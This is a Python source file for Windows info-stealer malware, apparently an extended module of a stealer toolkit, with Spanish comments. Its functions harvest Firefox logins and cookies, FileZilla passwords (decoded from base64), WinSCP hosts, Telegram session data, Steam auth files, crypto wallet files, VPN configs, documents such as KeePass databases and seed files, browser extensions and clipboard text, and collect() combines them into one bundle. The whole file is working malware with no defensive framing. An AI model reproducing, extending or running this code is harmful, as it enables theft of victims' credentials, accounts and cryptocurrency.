#!/usr/bin/env python3
# <<WU stealer ampliado: gecko, filezilla, steam, telegram, wallets reales, docs
import os, json, glob, zipfile, io, base64, subprocess, sqlite3, shutil, tempfile, re
from stealer import chromium, discord_tokens, wifi, system, dpapi, _copy

APPD = os.path.expandvars(r"%APPDATA%")
LOC = os.path.expandvars(r"%LOCALAPPDATA%")

def firefox():
    out = []
    for prof in glob.glob(os.path.join(APPD, r"Mozilla\Firefox\Profiles\*")):
        lj = os.path.join(prof, "logins.json")
        if os.path.exists(lj):
            try:
                for e in json.load(open(lj, encoding="utf-8")).get("logins", []):
                    out.append({"url": e.get("hostname"), "user": e.get("usernameField"),
                                "pass": "(cifrado NSS)" if e.get("encryptedPassword") else ""})
            except Exception: pass
        ck = os.path.join(prof, "cookies.sqlite")
        if os.path.exists(ck):
            try:
                c = sqlite3.connect(_copy(ck))
                for h, n, v in c.execute("SELECT host,name,value FROM moz_cookies LIMIT 300"):
                    out.append({"url": h, "user": "(cookie)", "pass": f"{n}={v}"})
                c.close()
            except Exception: pass
    return out

def filezilla():
    out = []
    for f in ("recentservers.xml", "sitemanager.xml"):
        p = os.path.join(APPD, "FileZilla", f)
        if os.path.exists(p):
            txt = open(p, encoding="utf-8", errors="ignore").read()
            for h, u, pw in re.findall(r"<Host>(.*?)</Host>.*?<User>(.*?)</User>.*?<Pass encoding=\"base64\">(.*?)</Pass>", txt, re.S):
                try: pw = base64.b64decode(pw).decode("utf-8", "replace")
                except Exception: pass
                out.append({"app": "FileZilla", "url": h, "user": u, "pass": pw})
    return out

def winscp():
    out = []
    p = os.path.join(APPD, r"WinSCP.ini")
    if os.path.exists(p):
        txt = open(p, encoding="utf-8", errors="ignore").read()
        for h, u in re.findall(r"HostName=(\S+).*?UserName=(\S+)", txt, re.S)[:40]:
            out.append({"app": "WinSCP", "url": h, "user": u, "pass": "(ver ini)"})
    return out

def telegram():
    out = []
    for base in (os.path.join(APPD, "Telegram Desktop", "tdata"), os.path.join(LOC, "Telegram Desktop", "tdata")):
        if os.path.isdir(base):
            out.append({"app": "Telegram", "url": "tdata", "user": "sesion", "pass": base}); break
    return out

def steam():
    out = []
    for base in (r"C:\Program Files (x86)\Steam", r"C:\Program Files\Steam"):
        if os.path.isdir(base):
            for f in glob.glob(os.path.join(base, "ssfn*")):
                out.append({"app": "Steam", "url": f, "user": "ssfn", "pass": ""})
            vdf = os.path.join(base, "config", "loginusers.vdf")
            if os.path.exists(vdf):
                out.append({"app": "Steam", "url": vdf, "user": "loginusers", "pass": ""})
    return out

def wallets_files():
    out = []
    pats = [os.path.join(APPD, "Exodus", "exodus.wallet", "*"), os.path.join(APPD, "Electrum", "wallets", "*"),
            os.path.join(APPD, "Ethereum", "keystore", "*"), os.path.join(APPD, "Bitcoin", "*"),
            os.path.join(APPD, "monero-wallet-gui", "*")]
    for p in pats:
        for f in glob.glob(p)[:30]:
            if os.path.isfile(f): out.append({"app": "wallet", "url": f, "user": "", "pass": os.path.basename(f)})
    return out

def vpn():
    out = []
    for p in (os.path.join(APPD, "OpenVPN Connect", "profiles"), os.path.join(APPD, "OpenVPN", "config"),
              os.path.join(LOC, "NordVPN")):
        if os.path.exists(p):
            for f in glob.glob(os.path.join(p, "**", "*"), recursive=True)[:40]:
                if os.path.isfile(f): out.append({"app": "vpn", "url": f, "user": "", "pass": ""})
    return out

def documents():
    out = []
    for d in ("Desktop", "Documents", "Downloads"):
        base = os.path.join(os.path.expanduser("~"), d)
        if os.path.isdir(base):
            for f in glob.glob(os.path.join(base, "*.txt")) + glob.glob(os.path.join(base, "*.pdf")) + \
                     glob.glob(os.path.join(base, "*.doc*")) + glob.glob(os.path.join(base, "*.kdbx")) + \
                     glob.glob(os.path.join(base, "*.ovpn")) + glob.glob(os.path.join(base, "*seed*")) + \
                     glob.glob(os.path.join(base, "*.wallet")):
                out.append({"app": d, "url": f, "user": "", "pass": ""})
    return out[:150]

def clip():
    try:
        import ctypes
        u32 = ctypes.windll.user32
        u32.OpenClipboard(None); h = u32.GetClipboardData(13)
        v = ctypes.c_wchar_p(h).value if h else ""
        u32.CloseClipboard(); return v or ""
    except Exception: return ""

def browser_ext():
    out = []
    for b in ("Google/Chrome", "Microsoft/Edge", "BraveSoftware/Brave-Browser"):
        for ext in glob.glob(os.path.join(LOC, b, "User Data", "*", "Extensions", "*", "*", "manifest.json"))[:60]:
            out.append({"app": "ext", "url": ext.replace(os.path.expanduser("~"), "~"), "user": "", "pass": ""})
    return out

def collect():
    r = {}
    def put(k, fn):
        try:
            v = fn()
            if v: r[k] = {"items": v}
        except Exception: pass
    try:
        lg, ck = chromium()
        if lg: r["browsers"] = {"items": lg}
        if ck: r["cookies"] = {"items": ck}
    except Exception: pass
    put("firefox", firefox); put("filezilla", filezilla); put("winscp", winscp)
    put("tokens", discord_tokens); put("telegram", telegram); put("steam", steam)
    put("wallets", wallets_files); put("vpn", vpn); put("docs", documents)
    put("extensions", browser_ext); put("wifi", wifi); put("system", system)
    c = clip()
    if c: r["clipboard"] = {"items": [{"app": "clipboard", "url": "", "user": "", "pass": c[:4000]}]}
    return r
